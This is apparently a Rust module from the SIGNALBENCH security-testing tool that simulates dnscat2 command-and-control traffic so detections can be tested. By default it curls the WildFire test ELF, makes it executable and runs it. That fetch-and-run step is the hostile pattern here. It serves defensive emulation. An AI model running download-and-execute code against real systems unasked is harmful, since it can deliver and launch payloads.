// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

// SIGNALBENCH - DNS C2 Technique
// Dnscat2 C2 Telemetry (T1059 - Command and Scripting Interpreter)
//
// This module generates telemetry for C2 detection via dnscat2
// Developed by Simon Sigre (simon@gocortex.io)
// Part of the GoCortex.io platform for security testing and validation

use crate::config::TechniqueConfig;
use crate::techniques::{
    AttackTechnique, CleanupFuture, ExecuteFuture, Matrix, SimulationResult, Technique, TechniqueParameter,
};
use async_trait::async_trait;
use log::info;
use std::io::Write;
use std::time::Duration;
use crate::utils::bounded::Command;
use crate::utils::run_files::{param, remove_artifacts, RunFiles};

const DEFAULT_DIR: &str = "/tmp/signalbench_dnscat2";

// ======================================
// T1059 - Possible C2 via dnscat2
// ======================================
pub struct DnscatC2Test {}

#[async_trait]
impl AttackTechnique for DnscatC2Test {
    fn info(&self) -> Technique {
        Technique {
            id: "T1059".to_string(),
            name: "Possible C2 via dnscat2".to_string(),
            description: "Generates telemetry for C2 communications via dnscat2-style activities"
                .to_string(),
            category: "COMMAND_AND_CONTROL".to_string(),
            detection: "Monitor for unexpected binary downloads and execution".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
            parameters: vec![
                TechniqueParameter {
                    name: "download_url".to_string(),
                    description: "URL to download the dnscat2 test binary".to_string(),
                    required: false,
                    default: Some(
                        "https://wildfire.paloaltonetworks.com/publicapi/test/elf".to_string(),
                    ),
                },
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for the download and the execution log. Default: a new private directory, /tmp/signalbench_dnscat2_<random>. A directory you name is created (0700), or, if it exists, must be yours and not writable by anyone else".to_string(),
                    required: false,
                    default: Some(DEFAULT_DIR.to_string()),
                },
            ],
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        let requested_dir = param(config, "output_dir");

        let download_url = config
            .parameters
            .get("download_url")
            .unwrap_or(&"https://wildfire.paloaltonetworks.com/publicapi/test/elf".to_string())
            .clone();

        Box::pin(async move {
            crate::techniques::refuse_sinkhole_ssh_url(&download_url).await?;
            if dry_run {
                let dir = requested_dir.unwrap_or_else(|| format!("{DEFAULT_DIR}_<random>"));
                let output_file = format!("{dir}/dnscat2");
                info!("[DRY RUN] Would download file from {download_url} to {output_file}");
                info!("[DRY RUN] Would execute dnscat2 client to generate C2 telemetry");

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would download and execute dnscat2 client".to_string(),
                    artifacts: vec![output_file],
                    cleanup_required: false,
                });
            }

            // A private directory of this run's own: what is executed below is
            // what this run downloaded, and nobody else can swap it.  Whatever
            // was made goes again if the run ends in an error.
            let mut run = RunFiles::new();
            let output_dir = run.dir(requested_dir.as_deref(), DEFAULT_DIR)?;
            let output_file = run.claim(&format!("{output_dir}/dnscat2"))?;

            // Download the file using curl (-sS: quiet, but say why it failed;
            // -f: an error page is a failed download, not a client to run)
            info!("Downloading dnscat2 C2 test client from {download_url}");

            let curl_output = Command::new("curl")
                .arg("-sS")
                .arg("-f")
                .arg("-L")
                .arg(&download_url)
                .arg("-o")
                .arg(&output_file)
                .limit(Duration::from_secs(60))
                .output()
                .await
                .map_err(|e| format!("Failed to download file with curl: {e}"))?;

            if !curl_output.status.success() {
                let stderr = String::from_utf8_lossy(&curl_output.stderr);
                return Err(format!(
                    "Failed to download file (curl exit {}): {}",
                    curl_output.status.code().unwrap_or(-1),
                    stderr.trim()
                ));
            }

            info!("Successfully downloaded file to {output_file}");

            // Make the file executable
            std::fs::set_permissions(
                &output_file,
                std::os::unix::fs::PermissionsExt::from_mode(0o755),
            )
            .map_err(|e| format!("Failed to set file permissions: {e}"))?;

            info!("Downloaded file to {output_file}");

            // Execute the file
            info!("Executing dnscat2 binary (simulation)");

            let output = Command::new(&output_file)
                .args(["--help"])
                .limit(Duration::from_secs(30))
                .output()
                .await
                .map_err(|e| format!("Failed to execute file: {e}"))?;

            let stdout = String::from_utf8_lossy(&output.stdout);
            let stderr = String::from_utf8_lossy(&output.stderr);

            // Log output for analysis
            let log_file = format!("{output_dir}/execution_log.txt");
            let mut log = run.create(&log_file)?;

            writeln!(log, "=== Dnscat2 C2 Simulation Log ===")
                .map_err(|e| format!("Failed to write to log file: {e}"))?;

            writeln!(log, "Exit Code: {}", output.status.code().unwrap_or(-1))
                .map_err(|e| format!("Failed to write to log file: {e}"))?;

            writeln!(log, "=== STDOUT ===\n{stdout}")
                .map_err(|e| format!("Failed to write to log file: {e}"))?;

            writeln!(log, "=== STDERR ===\n{stderr}")
                .map_err(|e| format!("Failed to write to log file: {e}"))?;

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: format!("Successfully downloaded and executed dnscat2 C2 client for telemetry generation ({output_file})"),
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move { remove_artifacts(artifacts) })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;

    fn config(output_dir: &str, url: &str) -> TechniqueConfig {
        let mut parameters = HashMap::new();
        parameters.insert("output_dir".to_string(), output_dir.to_string());
        parameters.insert("download_url".to_string(), url.to_string());
        TechniqueConfig {
            parameters,
            ..Default::default()
        }
    }

    /// val110 IE-6 / net-08: a dry run created the output directory.
    #[tokio::test]
    async fn a_dry_run_writes_nothing() {
        let temp = tempfile::tempdir().unwrap();
        let dir = temp.path().join("signalbench_dnscat2");
        let r = DnscatC2Test {}
            .execute(&config(dir.to_str().unwrap(), "file:///nonexistent"), true)
            .await
            .unwrap();
        assert!(r.success);
        assert!(!dir.exists(), "dry run left {}", dir.display());
    }

    /// val110 IE-6: a failed download returned Err and left the directory
    /// behind (the runner does not call cleanup after an execute error).
    #[tokio::test]
    async fn a_failed_download_removes_the_directory_it_made() {
        let temp = tempfile::tempdir().unwrap();
        let dir = temp.path().join("signalbench_dnscat2");
        let r = DnscatC2Test {}
            .execute(
                &config(dir.to_str().unwrap(), "file:///nonexistent/signalbench/elf"),
                false,
            )
            .await;
        assert!(r.is_err(), "a download that cannot succeed must fail");
        assert!(!dir.exists(), "failed run left {}", dir.display());
    }

    /// rc safety S5: a /tmp/signalbench_dnscat2 another user had made was
    /// used, and the file in it executed as root.
    #[tokio::test]
    async fn only_this_runs_download_is_executed_and_from_its_own_directory() {
        use std::os::unix::fs::PermissionsExt;
        let temp = tempfile::tempdir().unwrap();
        let ran = temp.path().join("ran");
        let payload = temp.path().join("payload");
        std::fs::write(&payload, format!("#!/bin/sh\necho \"$0\" >> {}\n", ran.display())).unwrap();
        let url = format!("file://{}", payload.display());
        let planted = temp.path().join("planted");
        std::fs::create_dir(&planted).unwrap();
        std::fs::write(planted.join("dnscat2"), "#!/bin/sh\ntrue\n").unwrap();
        // there already: never overwritten, never executed
        let e = DnscatC2Test {}
            .execute(&config(planted.to_str().unwrap(), &url), false)
            .await
            .unwrap_err();
        assert!(e.contains("refused"), "{e}");
        std::fs::set_permissions(&planted, std::fs::Permissions::from_mode(0o1777)).unwrap();
        let e = DnscatC2Test {}
            .execute(&config(planted.to_str().unwrap(), &url), false)
            .await
            .unwrap_err();
        assert!(e.contains("directory refused"), "{e}");
        assert!(!ran.exists());
        // the default: a directory of its own beside the documented one
        let r = DnscatC2Test {}.execute(&config("", &url), false).await.unwrap();
        let binary = std::fs::read_to_string(&ran).unwrap();
        assert!(binary.starts_with(&format!("{DEFAULT_DIR}_")), "{binary}");
        let dir = std::path::Path::new(binary.trim()).parent().unwrap();
        assert_eq!(std::fs::metadata(dir).unwrap().permissions().mode() & 0o777, 0o700);
        DnscatC2Test {}.cleanup(&r.artifacts).await.unwrap();
        assert!(!dir.exists());
    }
}
